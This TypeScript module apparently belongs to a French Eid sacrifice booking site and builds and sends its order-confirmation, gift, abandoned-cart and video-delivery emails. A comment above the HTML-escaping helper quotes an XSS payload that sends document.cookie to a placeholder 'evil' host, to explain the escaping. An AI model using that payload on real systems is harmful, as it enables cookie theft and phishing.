import { intentionLabel } from "@/lib/intention";
import { Resend } from "resend";
import type { Order } from "@/types";
import { unsubscribeHeaders, unsubscribeUrl } from "@/lib/unsubscribe";
import { createServiceRoleClient } from "@/lib/supabase/server";
import { AID_YEAR, MAX_QUANTITY_PER_ORDER, PRICE_AMOUNT, VIDEO_GUARANTEE_DAYS } from "@/lib/constants";
import type { OrderMessageKind } from "@/lib/order-messages";
import { expandOrderToSacrifices } from "@/lib/sacrifices";
import { hasFullJourney, LOCALE_CONFIG, localeUrl, ordinal, parseLocale, type Locale } from "@/lib/i18n";
import { aidLabel, bookingStartLabel, orderCutoffLabel } from "@/lib/locale-dates";
import { getEmailT } from "@/lib/messages/emails";
import { euroLabel, minusSign } from "@/lib/money";
import { campaignKey, type AnnouncementKind } from "@/lib/announcements";
import { getBaseUrl, orderRef as formatOrderRef } from "@/lib/utils";

/** Check si un email a été désinscrit. Cas marketing uniquement.
 *
 * LÈVE sur erreur DB (transitoire) au lieu de retourner une valeur : ainsi
 * l'appelant (cron/broadcast, tous en try/catch) ne marque PAS l'email comme
 * envoyé → il sera retenté au prochain run, plutôt que silencieusement perdu.
 * Auparavant : une erreur de requête renvoyait `false` (on spammait un
 * désinscrit) et une exception renvoyait `true` (email perdu + marqué envoyé,
 * jamais re-tenté) — deux comportements incohérents. Ne renvoie `true` QUE si
 * une désinscription est réellement enregistrée. */
async function isUnsubscribed(email: string): Promise<boolean> {
  const supabase = createServiceRoleClient();
  const { data, error } = await supabase
    .from("email_unsubscribes")
    .select("email")
    .eq("email", email.toLowerCase())
    .maybeSingle();
  if (error) {
    throw new Error(`isUnsubscribed check failed: ${error.message}`);
  }
  return !!data;
}

let _resend: Resend | null = null;

function getResend(): Resend {
  if (!_resend) {
    _resend = new Resend(process.env.RESEND_API_KEY);
  }
  return _resend;
}

type SendEmailParams = Parameters<Resend["emails"]["send"]>[0];

/**
 * Envoi via Resend qui LÈVE en cas d'échec. Le SDK ne lève pas : il renvoie
 * `{ data: null, error }`. Sans ce contrôle, tous les appelants (webhook,
 * crons, livraison vidéo) considéraient l'email comme parti et posaient
 * leur marqueur `*_sent_at` alors que rien n'avait été envoyé.
 */
async function sendEmail(message: SendEmailParams) {
  // L'expéditeur est une adresse noreply : sans ceci, la réponse d'un client se perd.
  const params = { replyTo: SUPPORT_EMAIL, ...message };
  let result = await getResend().emails.send(params);
  // Resend limite le nombre d'envois par seconde : à l'ouverture, ou pendant un
  // envoi groupé, on patiente au lieu de perdre l'email.
  for (let i = 0; i < 4 && result.error?.name === "rate_limit_exceeded"; i++) {
    await new Promise((r) => setTimeout(r, 600 * (i + 1) + Math.random() * 400));
    result = await getResend().emails.send(params);
  }
  if (result.error) {
    throw new Error(`Resend: ${result.error.name ?? "error"} — ${result.error.message}`);
  }
  return result;
}

const FROM = "Qurbaniya <noreply@qurbaniya.fr>";
const SUPPORT_EMAIL = "support@qurbaniya.fr";
const WHATSAPP_NUMBER = "+33 7 44 79 88 83";
const WHATSAPP_LINK = "https://wa.me/33744798883";

/**
 * Échappe les caractères HTML dans un input client avant de l'injecter
 * dans les templates emails (HTML brut). Sans cette protection, un client
 * malicieux pourrait commander avec une niyyah contenant du HTML/JS
 * (ex: `<img src=x onerror=fetch("//evil/"+document.cookie)>`) qui serait
 * rendu dans la boîte du destinataire — vecteur phishing direct.
 *
 * Couvre `niyyah`, `prenom`, `nom`, `recipient_name`, `recipient_message`,
 * et toute autre saisie libre client.
 */
function esc(value: string | null | undefined): string {
  if (value === null || value === undefined) return "";
  return String(value)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#39;");
}

/* ── Base template wrapper — fond crème, hero accueillant ── */
function emailLayout(
  content: string,
  recipientEmail?: string,
  locale: Locale = "fr",
  footerNote?: string
): string {
  const t = getEmailT(locale);
  const unsubLink = recipientEmail ? unsubscribeUrl(recipientEmail, locale) : null;
  const { dir } = LOCALE_CONFIG[locale];
  const html = `
<!DOCTYPE html>
<html lang="${locale}"${dir === "rtl" ? ' dir="rtl"' : ""}>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<meta name="color-scheme" content="light">
<meta name="supported-color-schemes" content="light">
</head>
<body style="margin:0;padding:0;background:#F7F3ED;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Helvetica,Arial,sans-serif;">
<table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#F7F3ED;">
<tr><td align="center" style="padding:32px 16px;">
<table role="presentation" width="600" cellpadding="0" cellspacing="0"${dir === "rtl" ? ' dir="rtl"' : ""} style="max-width:600px;width:100%;background:#FEFCF8;border-radius:16px;box-shadow:0 4px 24px rgba(26,26,24,0.06);overflow:hidden;">

  <!-- Header vert foncé -->
  <tr><td style="background:#1B4332;padding:28px 24px;text-align:center;">
    <span style="font-family:Georgia,serif;font-size:26px;font-weight:bold;letter-spacing:0.5px;">
      <span style="color:#FEFCF8;">QURBANI</span><span style="color:#D4A843;">YA</span>
    </span>
    <p style="margin:6px 0 0;color:#D4A843;font-size:12px;letter-spacing:2px;text-transform:uppercase;font-family:Helvetica,Arial,sans-serif;">${t("Sacrifice de l'Aïd al-Adha")}</p>
  </td></tr>

  <!-- Content -->
  <tr><td style="padding:40px 32px;font-family:Helvetica,Arial,sans-serif;font-size:16px;line-height:1.7;color:#1A1A18;">
    ${content}
  </td></tr>

  <!-- Footer crème -->
  <tr><td style="background:#EFE9DF;padding:28px 24px;text-align:center;font-family:Helvetica,Arial,sans-serif;font-size:13px;color:#5C5347;line-height:1.7;border-top:1px solid #E5DCC9;">
    <p style="margin:0 0 12px;font-weight:bold;color:#1A1A18;">Qurbaniya.fr</p>
    <p style="margin:0 0 12px;color:#5C5347;">${t("Votre sacrifice conforme à la Sunnah")}</p>
    <p style="margin:0 0 16px;">
      <a href="mailto:${SUPPORT_EMAIL}" style="color:#1B4332;text-decoration:none;font-weight:bold;">${SUPPORT_EMAIL}</a>
      <span style="color:#8C8279;">&nbsp;·&nbsp;</span>
      <a href="${WHATSAPP_LINK}" style="color:#1B4332;text-decoration:none;font-weight:bold;">WhatsApp ${WHATSAPP_NUMBER}</a>
    </p>
    <p style="margin:0;font-size:11px;color:#8C8279;">
      ${footerNote ?? t("Vous recevez cet email suite à votre commande sur qurbaniya.fr")}
    </p>
    ${unsubLink ? `<p style="margin:8px 0 0;font-size:11px;color:#8C8279;">
      <a href="${unsubLink}" style="color:#8C8279;text-decoration:underline;">${t("Se désinscrire des emails promotionnels")}</a>
    </p>` : ""}
  </td></tr>

</table>
</td></tr>
</table>
</body>
</html>`;
  return dir === "rtl" ? mirrorStyles(html) : html;
}

/**
 * Styles d'un email lu de droite à gauche. Les messageries ignorent les
 * propriétés logiques (margin-inline…) : on inverse gauche et droite ici.
 * L'espacement des lettres et l'italique déforment l'écriture arabe.
 */
function mirrorStyles(html: string): string {
  return html
    .replaceAll("text-align:right", "text-align:left")
    .replaceAll("border-left:4px", "border-right:4px")
    .replaceAll("border-radius:0 8px 8px 0", "border-radius:8px 0 0 8px")
    .replaceAll("padding-right:16px", "padding-left:16px")
    .replaceAll("padding:12px 14px 12px 0", "padding:12px 0 12px 14px")
    .replace(/font-style:italic;?|letter-spacing:[\d.]+px;?/g, "");
}

/* ── Helper: bouton or principal ── */
function goldButton(text: string, href: string): string {
  return `
<table role="presentation" cellpadding="0" cellspacing="0" style="margin:32px auto;">
<tr><td align="center" style="background:#B8860B;border-radius:10px;box-shadow:0 4px 12px rgba(184,134,11,0.25);">
  <a href="${href}" target="_blank" style="display:inline-block;padding:16px 36px;font-family:Helvetica,Arial,sans-serif;font-size:15px;font-weight:bold;color:#FEFCF8;text-decoration:none;text-transform:uppercase;letter-spacing:1px;">
    ${text}
  </a>
</td></tr>
</table>`;
}

/* ── Helper: étape numérotée ── */
function stepItem(num: string, title: string, text: string): string {
  return `
<tr>
  <td style="padding:12px 14px 12px 0;vertical-align:top;width:40px;">
    <span style="display:inline-block;width:32px;height:32px;line-height:32px;text-align:center;border-radius:50%;background:#1B4332;color:#D4A843;font-weight:bold;font-size:14px;font-family:Helvetica,Arial,sans-serif;">${num}</span>
  </td>
  <td style="padding:12px 0;font-family:Helvetica,Arial,sans-serif;">
    <p style="margin:0 0 4px;color:#1A1A18;font-size:15px;font-weight:bold;">${title}</p>
    <p style="margin:0;color:#5C5347;font-size:14px;line-height:1.6;">${text}</p>
  </td>
</tr>`;
}

/* ── Helpers: langue, montants et intentions ── */

/** Langue de la commande (colonne `locale`, migration 0034), français par défaut. */
function orderLocale(order: Order): Locale {
  const locale = parseLocale(order.locale);
  return hasFullJourney(locale) ? locale : "fr";
}

/** « 140,00 € » dans les emails français, sinon comme sur le site. */
function money(amount: number, locale: Locale): string {
  return locale === "fr"
    ? `${amount.toFixed(2).replace(".", ",")} €`
    : euroLabel(amount, locale);
}

/* ── Helper: référence commande ── */
function orderRef(order: Order): string {
  return formatOrderRef(order.id, order.season);
}

/* ═══════════════════════════════════════════
   EMAIL 1 — CONFIRMATION DE COMMANDE
   ═══════════════════════════════════════════ */
/** L'acheteur a demandé que le bénéficiaire du cadeau soit prévenu par email. */
export function shouldNotifyRecipient(
  order: Order
): order is Order & { recipient_email: string } {
  return (
    order.is_gift &&
    order.notify_recipient &&
    !!order.recipient_email &&
    order.recipient_email !== order.email
  );
}

export async function sendOrderConfirmation(order: Order) {
  const locale = orderLocale(order);
  const t = getEmailT(locale);
  const ref = orderRef(order);

  // ─── Calcul du montant réellement payé ───
  // order.amount = prix unitaire (140€). Pour les commandes multi-moutons
  // (quantity > 1), le total brut = amount × quantity. Le discount éventuel
  // s'applique sur la session entière.
  const qty = order.quantity ?? 1;
  const discount = order.discount_amount ?? 0;
  const grossAmount = order.amount * qty;
  const netAmount = grossAmount - discount;
  const fmt = (n: number) => money(n, locale);

  const html = emailLayout(`
    <!-- Hero coche verte -->
    <table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="margin:0 0 28px;">
      <tr><td align="center">
        <table role="presentation" cellpadding="0" cellspacing="0">
          <tr><td align="center" style="background:#E8F0EB;width:80px;height:80px;border-radius:50%;text-align:center;vertical-align:middle;">
            <span style="font-size:42px;line-height:80px;color:#2D6A4F;">&#10003;</span>
          </td></tr>
        </table>
      </td></tr>
    </table>

    <h1 style="color:#1A1A18;font-size:26px;margin:0 0 12px;font-weight:bold;text-align:center;font-family:Georgia,serif;">
      ${t("Barakallah fikoum, {name} !", { name: esc(order.prenom) })}
    </h1>

    <p style="margin:0 0 32px;color:#5C5347;font-size:16px;text-align:center;line-height:1.6;">
      ${t("Votre sacrifice a bien été enregistré.")}<br>
      <em style="color:#B8860B;">${t("Qu'Allah l'accepte de vous.")}</em>
    </p>

    <!-- Récap commande -->
    <table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#F7F3ED;border:1px solid #EFE9DF;border-radius:12px;margin:0 0 32px;">
      <tr><td style="padding:24px;">
        <p style="margin:0 0 16px;color:#8C8279;font-size:11px;letter-spacing:1.5px;text-transform:uppercase;font-weight:bold;">${t("Récapitulatif")}</p>
        <table role="presentation" width="100%" cellpadding="0" cellspacing="0">
          <tr>
            <td style="color:#5C5347;font-size:14px;padding:6px 0;">${t("Commande")}</td>
            <td style="color:#1A1A18;font-size:14px;padding:6px 0;text-align:right;font-weight:bold;font-family:monospace;">${ref}</td>
          </tr>
          ${qty > 1 ? `
          <tr>
            <td style="color:#5C5347;font-size:14px;padding:6px 0;">${t("Nombre de moutons")}</td>
            <td style="color:#1A1A18;font-size:14px;padding:6px 0;text-align:right;font-weight:bold;">${qty} × ${fmt(order.amount)}</td>
          </tr>
          ` : ""}
          ${discount > 0 ? `
          <tr>
            <td style="color:#5C5347;font-size:14px;padding:6px 0;">${t("Sous-total")}</td>
            <td style="color:#5C5347;font-size:14px;padding:6px 0;text-align:right;text-decoration:line-through;">${fmt(grossAmount)}</td>
          </tr>
          <tr>
            <td style="color:#5C5347;font-size:14px;padding:6px 0;">${t("Avoir")}</td>
            <td style="color:#2D6A4F;font-size:14px;padding:6px 0;text-align:right;font-weight:bold;">${minusSign(locale)}${fmt(discount)}</td>
          </tr>
          ` : ""}
          <tr>
            <td style="color:#5C5347;font-size:14px;padding:6px 0;">${t("Montant payé")}</td>
            <td style="color:#1B4332;font-size:14px;padding:6px 0;text-align:right;font-weight:bold;">${fmt(netAmount)}</td>
          </tr>
          ${(() => {
            // Multi-sacrifices : afficher une ligne par sacrifice
            // (intention + niyyah). Pour 1 mouton, format classique.
            const sacrificesList =
              Array.isArray(order.sacrifices) && order.sacrifices.length > 0
                ? order.sacrifices
                : [{ niyyah: order.niyyah, intention: order.intention }];
            if (sacrificesList.length === 1) {
              return `
                <tr>
                  <td style="color:#5C5347;font-size:14px;padding:6px 0;">${t("Intention")}</td>
                  <td style="color:#1A1A18;font-size:14px;padding:6px 0;text-align:right;">${t(intentionLabel(order.intention, order.is_gift))}</td>
                </tr>
                <tr>
                  <td style="color:#5C5347;font-size:14px;padding:6px 0;">${t("Niyyah")}</td>
                  <td style="color:#B8860B;font-size:14px;padding:6px 0;text-align:right;font-weight:bold;font-family:Georgia,serif;font-style:italic;">${esc(order.niyyah)}</td>
                </tr>
              `;
            }
            return sacrificesList
              .map(
                (s, i) => `
                  <tr>
                    <td style="color:#5C5347;font-size:14px;padding:6px 0;">${t("{nth} sacrifice", { nth: ordinal(i + 1, locale) })}</td>
                    <td style="color:#1A1A18;font-size:14px;padding:6px 0;text-align:right;">
                      <span style="color:#5C5347;">${t(intentionLabel(s.intention, order.is_gift))} · </span>
                      <span style="color:#B8860B;font-family:Georgia,serif;font-style:italic;font-weight:bold;">${esc(s.niyyah)}</span>
                    </td>
                  </tr>
                `
              )
              .join("");
          })()}
          ${order.is_gift && order.recipient_name ? `<tr>
            <td style="color:#5C5347;font-size:14px;padding:6px 0;">${t("Offert à")}</td>
            <td style="color:#1A1A18;font-size:14px;padding:6px 0;text-align:right;font-weight:bold;">🎁 ${esc(order.recipient_name)}</td>
          </tr>` : ""}
        </table>
      </td></tr>
    </table>

    <!-- Cheikh -->
    <table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#FEFCF8;border:1px solid #EFE9DF;border-radius:12px;margin:0 0 32px;">
      <tr><td style="padding:20px;">
        <table role="presentation" width="100%" cellpadding="0" cellspacing="0">
          <tr>
            <td style="vertical-align:middle;width:72px;padding-right:16px;">
              <img src="https://qurbaniya.fr/cheikhChamsouddin.jpg" alt="${t("Cheikh Chamsouddin")}" width="64" height="64" style="display:block;width:64px;height:64px;border-radius:50%;object-fit:cover;border:2px solid #D4A843;">
            </td>
            <td style="vertical-align:middle;">
              <p style="margin:0 0 4px;color:#8C8279;font-size:11px;letter-spacing:1.5px;text-transform:uppercase;font-weight:bold;">${t("Votre sacrifice supervisé par")}</p>
              <p style="margin:0 0 2px;color:#1A1A18;font-size:16px;font-weight:bold;">${t("Cheikh Chamsouddin")}</p>
              <p style="margin:0;color:#5C5347;font-size:13px;">${t("Conformité Sunnah garantie")}</p>
            </td>
          </tr>
        </table>
      </td></tr>
    </table>

    <h2 style="color:#1A1A18;font-size:18px;margin:0 0 8px;font-weight:bold;font-family:Georgia,serif;">
      ${t("Ce qui se passe ensuite")}
    </h2>
    <p style="margin:0 0 20px;color:#5C5347;font-size:14px;">
      ${t("Vous n'avez plus rien à faire. Voici le déroulé :")}
    </p>

    <table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="margin:0 0 28px;">
      ${stepItem("1", t("Rappel à J-7"), t("Un email pour vous rappeler la date du sacrifice et vérifier vos coordonnées."))}
      ${stepItem("2", t("Jour de l'Aïd"), t("Le sacrifice est effectué en votre nom par le cheikh, dans le respect total de la Sunnah."))}
      ${stepItem("3", t("Vidéo nominative"), t("Vous recevez la preuve vidéo par email une fois le sacrifice accompli — le jour de l'Aïd, et au plus tard durant les 3 jours de l'Aïd selon la zone et les imprévus sur place."))}
    </table>

    <!-- Où arrivera la vidéo -->
    <table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#E8F0EB;border-left:4px solid #2D6A4F;border-radius:0 8px 8px 0;margin:0 0 28px;">
      <tr><td style="padding:16px 20px;">
        <p style="margin:0 0 4px;color:#1B4332;font-size:14px;font-weight:bold;">
          📩 ${t("Où recevrez-vous votre vidéo ?")}
        </p>
        <p style="margin:0;color:#1B4332;font-size:13px;line-height:1.6;">
          ${order.whatsapp_consent ? t("À cette adresse email, et aussi sur WhatsApp quand c'est possible. Pensez à regarder dans vos courriers indésirables.") : t("À cette adresse email. Pensez à regarder dans vos courriers indésirables.")}
        </p>
      </td></tr>
    </table>

    ${goldButton(t("SUIVRE MON SACRIFICE"), localeUrl(`/ma-commande/${order.id}`, locale))}

    <p style="margin:0 0 16px;color:#5C5347;font-size:13px;text-align:center;line-height:1.6;">
      ${t("Conservez ce lien : il permet de suivre l'avancement de votre sacrifice (paiement, sourcing, jour de l'Aïd, vidéo) à tout moment.")}
      ${
        // L'espace client n'existe qu'en français.
        locale === "fr"
          ? 'Vous pouvez aussi retrouver toutes vos commandes dans <a href="https://qurbaniya.fr/mes-commandes" style="color:#B8860B;">votre espace</a>, avec cette adresse email.'
          : ""
      }
    </p>


    <p style="margin:0;color:#5C5347;font-size:14px;text-align:center;line-height:1.7;">
      ${t("Une question ? Écrivez à")} <a href="mailto:${SUPPORT_EMAIL}" style="color:#1B4332;text-decoration:none;font-weight:bold;">${SUPPORT_EMAIL}</a><br>
      ${t("ou contactez-nous sur")} <a href="${WHATSAPP_LINK}" style="color:#1B4332;text-decoration:none;font-weight:bold;">WhatsApp</a>.
    </p>
  `, order.email, locale);

  const result = await sendEmail({
    from: FROM,
    to: order.email,
    headers: unsubscribeHeaders(order.email),
    subject: qty > 1
      ? t("✅ Vos {n} sacrifices Aïd {year} sont confirmés — Qurbaniya", { n: qty, year: AID_YEAR })
      : t("✅ Votre sacrifice Aïd {year} est confirmé — Qurbaniya", { year: AID_YEAR }),
    html,
  });

  console.log("Email confirmation sent:", result.data?.id ?? "ok");

  return result;
}

/* ═══════════════════════════════════════════
   EMAIL 1 bis — ANNONCE AU BÉNÉFICIAIRE D'UN CADEAU
   ═══════════════════════════════════════════
   Email léger, sans facture, avec le mot personnel de l'acheteur. */
export async function sendGiftAnnouncement(order: Order & { recipient_email: string }) {
  // Le bénéficiaire reçoit l'email dans la langue de l'acheteur.
  const locale = orderLocale(order);
  const t = getEmailT(locale);
  const recipName = order.recipient_name?.trim() || "Salam";
  const personalMessage = order.recipient_message?.trim() || "";
  const html = emailLayout(`
    <h1 style="color:#1A1A18;font-size:24px;margin:0 0 12px;font-weight:bold;text-align:center;font-family:Georgia,serif;">
      ${t("Un cadeau pour vous, {name}", { name: esc(recipName) })}
    </h1>
    <p style="margin:0 0 24px;color:#5C5347;font-size:15px;line-height:1.7;text-align:center;">
      ${t("{buyer} vous a offert un sacrifice de l'Aïd al-Adha {year} via Qurbaniya — qu'Allah récompense cette générosité.", {
        buyer: `<strong>${esc(order.prenom)} ${esc(order.nom)}</strong>`,
        year: AID_YEAR,
      })}
    </p>
    ${personalMessage ? `
    <table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#FDF6E3;border-left:4px solid #D4A843;border-radius:0 8px 8px 0;margin:0 0 24px;">
      <tr><td style="padding:16px 20px;">
        <p style="margin:0 0 6px;color:#8B6508;font-size:11px;letter-spacing:1.5px;text-transform:uppercase;font-weight:bold;">${t("Mot personnel")}</p>
        <p style="margin:0;color:#5C5347;font-size:14px;line-height:1.6;font-style:italic;font-family:Georgia,serif;">${locale === "en" ? `“${esc(personalMessage)}”` : `« ${esc(personalMessage)} »`}</p>
      </td></tr>
    </table>` : ""}
    <p style="margin:0 0 18px;color:#5C5347;font-size:14px;line-height:1.7;">
      ${t("Le sacrifice est programmé pour le <strong>{date}</strong>, jour de l'Aïd. Vous recevrez la vidéo nominative à cette adresse une fois le sacrifice accompli, au plus tard durant les 3 jours de l'Aïd selon la zone.", {
        date: aidLabel(locale, "long"),
      })}
    </p>
    <p style="margin:0;color:#5C5347;font-size:13px;text-align:center;line-height:1.6;font-style:italic;font-family:Georgia,serif;">
      ${t("Qu'Allah accepte ce sacrifice de {name}.", { name: esc(order.prenom) })}
    </p>
  `, order.recipient_email, locale);

  return sendEmail({
    from: FROM,
    to: order.recipient_email,
    headers: unsubscribeHeaders(order.recipient_email),
    subject: t("🎁 {name} vous offre un sacrifice Aïd {year}", { name: order.prenom, year: AID_YEAR }),
    html,
  });
}

/* ═══════════════════════════════════════════
   EMAIL 5 — RELANCE PANIER ABANDONNÉ
   ═══════════════════════════════════════════ */
export async function sendAbandonedCartReminder(order: Order, resumeUrl: string) {
  if (await isUnsubscribed(order.email)) {
    console.log("Skip abandoned cart — unsubscribed:", order.email);
    return null;
  }

  const locale = orderLocale(order);
  const t = getEmailT(locale);

  // ─── Multi-mouton + discount handling (aligné sur sendOrderConfirmation) ──
  // Même logique : amount = prix unitaire (140), total = amount × qty,
  // discount_amount déduit du total. Et si sacrifices[] est rempli, on liste
  // chaque sacrifice (intention + niyyah) au lieu d'une seule ligne.
  const qty = order.quantity ?? 1;
  const discount = order.discount_amount ?? 0;
  const grossAmount = order.amount * qty;
  const netAmount = grossAmount - discount;
  const fmt = (n: number) => money(n, locale);

  const sacrificesList =
    Array.isArray(order.sacrifices) && order.sacrifices.length > 0
      ? order.sacrifices
      : [{ niyyah: order.niyyah, intention: order.intention }];

  const cartIntro = {
    pour_moi: "Votre commande pour un sacrifice pour vous-même au nom de {name} est en attente de paiement.",
    famille: "Votre commande pour un sacrifice pour votre famille au nom de {name} est en attente de paiement.",
    sadaqa: "Votre commande pour un sacrifice en sadaqa au nom de {name} est en attente de paiement.",
  } as const;

  // Phrase d'accroche : adapte au pluriel et liste les niyyahs si multi
  const introSentence =
    sacrificesList.length === 1
      ? t(order.is_gift && order.intention === "pour_moi" ? "Votre commande pour un sacrifice au nom de {name} est en attente de paiement." : cartIntro[order.intention], {
          name: `<strong style="color:#1A1A18;font-family:Georgia,serif;font-style:italic;">${esc(order.niyyah)}</strong>`,
        })
      : t("Votre commande pour <strong>{n} sacrifices</strong> est en attente de paiement.", { n: qty });

  const html = emailLayout(`
    <h1 style="color:#1A1A18;font-size:25px;margin:0 0 12px;font-weight:bold;font-family:Georgia,serif;">
      ${t("Vous y étiez presque, {name}", { name: esc(order.prenom) })}
    </h1>

    <p style="margin:0 0 24px;color:#5C5347;font-size:15px;line-height:1.7;">
      ${introSentence}
      ${t("L'Aïd al-Adha {year} est prévu le {date}. Vous pouvez annuler et être remboursé intégralement tant que le sacrifice n'a pas eu lieu.", { year: AID_YEAR, date: aidLabel(locale, "short") })}
    </p>

    <table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#F7F3ED;border:1px solid #EFE9DF;border-radius:12px;margin:0 0 28px;">
      <tr><td style="padding:20px 24px;">
        <p style="margin:0 0 12px;color:#8C8279;font-size:11px;letter-spacing:1.5px;text-transform:uppercase;font-weight:bold;">${t("Récap de votre commande")}</p>
        <table role="presentation" width="100%" cellpadding="0" cellspacing="0">
          <tr>
            <td style="color:#5C5347;font-size:14px;padding:5px 0;">${qty > 1 ? t("{n} sacrifices mouton — Aïd {year}", { n: qty, year: AID_YEAR }) : t("Sacrifice mouton — Aïd {year}", { year: AID_YEAR })}</td>
            <td style="color:#1A1A18;font-size:14px;padding:5px 0;text-align:right;font-weight:bold;">${qty > 1 ? `${qty} × ${fmt(order.amount)}` : fmt(order.amount)}</td>
          </tr>
          ${discount > 0 ? `
          <tr>
            <td style="color:#5C5347;font-size:14px;padding:5px 0;">${t("Sous-total")}</td>
            <td style="color:#5C5347;font-size:14px;padding:5px 0;text-align:right;text-decoration:line-through;">${fmt(grossAmount)}</td>
          </tr>
          <tr>
            <td style="color:#5C5347;font-size:14px;padding:5px 0;">${t("Avoir")}</td>
            <td style="color:#2D6A4F;font-size:14px;padding:5px 0;text-align:right;font-weight:bold;">${minusSign(locale)}${fmt(discount)}</td>
          </tr>
          ` : ""}
          <tr>
            <td style="color:#5C5347;font-size:14px;padding:5px 0;font-weight:bold;">${t("Total à payer")}</td>
            <td style="color:#1B4332;font-size:14px;padding:5px 0;text-align:right;font-weight:bold;">${fmt(netAmount)}</td>
          </tr>
          ${sacrificesList.length === 1
            ? `<tr>
                <td style="color:#5C5347;font-size:14px;padding:5px 0;">${t("Niyyah")}</td>
                <td style="color:#B8860B;font-size:14px;padding:5px 0;text-align:right;font-weight:bold;font-family:Georgia,serif;font-style:italic;">${esc(order.niyyah)}</td>
              </tr>`
            : sacrificesList
                .map(
                  (s, i) => `
                    <tr>
                      <td style="color:#5C5347;font-size:14px;padding:5px 0;">${t("{nth} sacrifice", { nth: ordinal(i + 1, locale) })}</td>
                      <td style="color:#1A1A18;font-size:14px;padding:5px 0;text-align:right;">
                        <span style="color:#5C5347;">${t(intentionLabel(s.intention, order.is_gift))} · </span>
                        <span style="color:#B8860B;font-family:Georgia,serif;font-style:italic;font-weight:bold;">${esc(s.niyyah)}</span>
                      </td>
                    </tr>
                  `
                )
                .join("")}
        </table>
      </td></tr>
    </table>

    ${goldButton(t("FINALISER MA COMMANDE"), resumeUrl)}

    <p style="margin:0 0 24px;color:#5C5347;font-size:13px;text-align:center;line-height:1.6;">
      ${t("Ce lien expire moins de 24 h après le début de votre commande.")}<br>
      ${t("Au-delà, il vous faudra recommencer le tunnel de réservation.")}
    </p>

    <table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#FDF6E3;border-left:4px solid #D4A843;border-radius:0 8px 8px 0;margin:0 0 24px;">
      <tr><td style="padding:14px 18px;">
        <p style="margin:0;color:#8B6508;font-size:13px;line-height:1.6;">
          <strong>${t("Une question, un doute ?")}</strong> ${t("Répondez à cet email ou écrivez-nous sur")}
          <a href="${WHATSAPP_LINK}" style="color:#1B4332;text-decoration:none;font-weight:bold;">WhatsApp</a>.
          ${t("On vous répond dans la journée.")}
        </p>
      </td></tr>
    </table>

    <p style="margin:0;color:#5C5347;font-size:13px;text-align:center;line-height:1.7;font-style:italic;font-family:Georgia,serif;">
      ${t("Qu'Allah vous facilite — toute l'équipe Qurbaniya.")}
    </p>
  `, order.email, locale);

  const result = await sendEmail({
    from: FROM,
    to: order.email,
    headers: unsubscribeHeaders(order.email),
    subject: t("{name}, votre sacrifice Aïd {year} vous attend", { name: order.prenom, year: AID_YEAR }),
    html,
  });

  console.log("Email abandoned cart reminder sent:", result.data?.id ?? "ok");
  return result;
}

/* ═══════════════════════════════════════════
   EMAIL 4 — LIVRAISON DE LA VIDÉO (ou des vidéos pour multi-mouton)
   ═══════════════════════════════════════════ */
// `videos` est une liste de signed URLs avec leur niyyah associée. Pour une
// commande single-mouton : 1 entrée. Pour multi-mouton : N entrées dans
// l'ordre des sacrifices. Affiche 1 bouton par vidéo, chacun annoté avec
// la niyyah correspondante (cohérent avec l'email de confirmation).
/** Un bouton par vidéo, précédé du nom du sacrifice s'il y en a plusieurs. */
function videoButtons(videos: Array<{ niyyah: string; url: string }>, locale: Locale): string {
  const t = getEmailT(locale);
  const isMulti = videos.length > 1;
  return videos
    .map((v, i) => {
      const label = isMulti
        ? `<p style="margin:0 0 8px;color:#8C8279;font-size:12px;letter-spacing:1.5px;text-transform:uppercase;font-weight:bold;text-align:center;">
             ${t("{nth} sacrifice — au nom de", { nth: ordinal(i + 1, locale) })} <span style="color:#B8860B;font-family:Georgia,serif;font-style:italic;text-transform:none;letter-spacing:0;">${esc(v.niyyah)}</span>
           </p>`
        : "";
      return `${label}${goldButton(isMulti ? t("VOIR CETTE VIDÉO") : t("VOIR MA VIDÉO"), v.url)}`;
    })
    .join('<div style="height:16px;"></div>');
}

export async function sendVideoDelivery(
  order: Order,
  videos: Array<{ niyyah: string; url: string }>
) {
  const locale = orderLocale(order);
  const t = getEmailT(locale);
  const isMulti = videos.length > 1;
  const firstNiyyah = videos[0]?.niyyah ?? order.niyyah;

  const videoBlocks = videoButtons(videos, locale);

  const intro = isMulti
    ? t("Vos {n} sacrifices ont été accomplis dans le respect total de la Sunnah. Voici les preuves vidéos nominatives que nous vous avions promises.", { n: videos.length })
    : t("Votre sacrifice au nom de {name} a été accompli dans le respect total de la Sunnah. Voici la preuve vidéo nominative que nous vous avions promise.", {
        name: `<strong style="color:#1A1A18;font-family:Georgia,serif;font-style:italic;">${esc(firstNiyyah)}</strong>`,
      });

  const title = isMulti
    ? t("Vos vidéos sont prêtes, {name}", { name: esc(order.prenom) })
    : t("Votre vidéo est prête, {name}", { name: esc(order.prenom) });

  const html = emailLayout(`
    <div style="text-align:center;margin:0 0 20px;">
      <span style="font-size:48px;">📹</span>
    </div>

    <h1 style="color:#1A1A18;font-size:26px;margin:0 0 8px;font-weight:bold;text-align:center;font-family:Georgia,serif;">
      ${title}
    </h1>

    <p style="text-align:center;margin:0 0 28px;color:#B8860B;font-size:15px;font-style:italic;font-family:Georgia,serif;">
      ${t("Taqabbal Allahou minna wa minkoum")}
    </p>

    <p style="margin:0 0 24px;color:#5C5347;font-size:15px;line-height:1.7;text-align:center;">
      ${intro}
    </p>

    ${videoBlocks}

    <!-- Avertissement délai -->
    <table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#FDF6E3;border-left:4px solid #D4A843;border-radius:0 8px 8px 0;margin:0 0 24px;">
      <tr><td style="padding:16px 20px;">
        <p style="margin:0 0 4px;color:#8B6508;font-size:14px;font-weight:bold;">
          ⏱ ${isMulti ? t("Ces liens restent valables 90 jours") : t("Ce lien reste valable 90 jours")}
        </p>
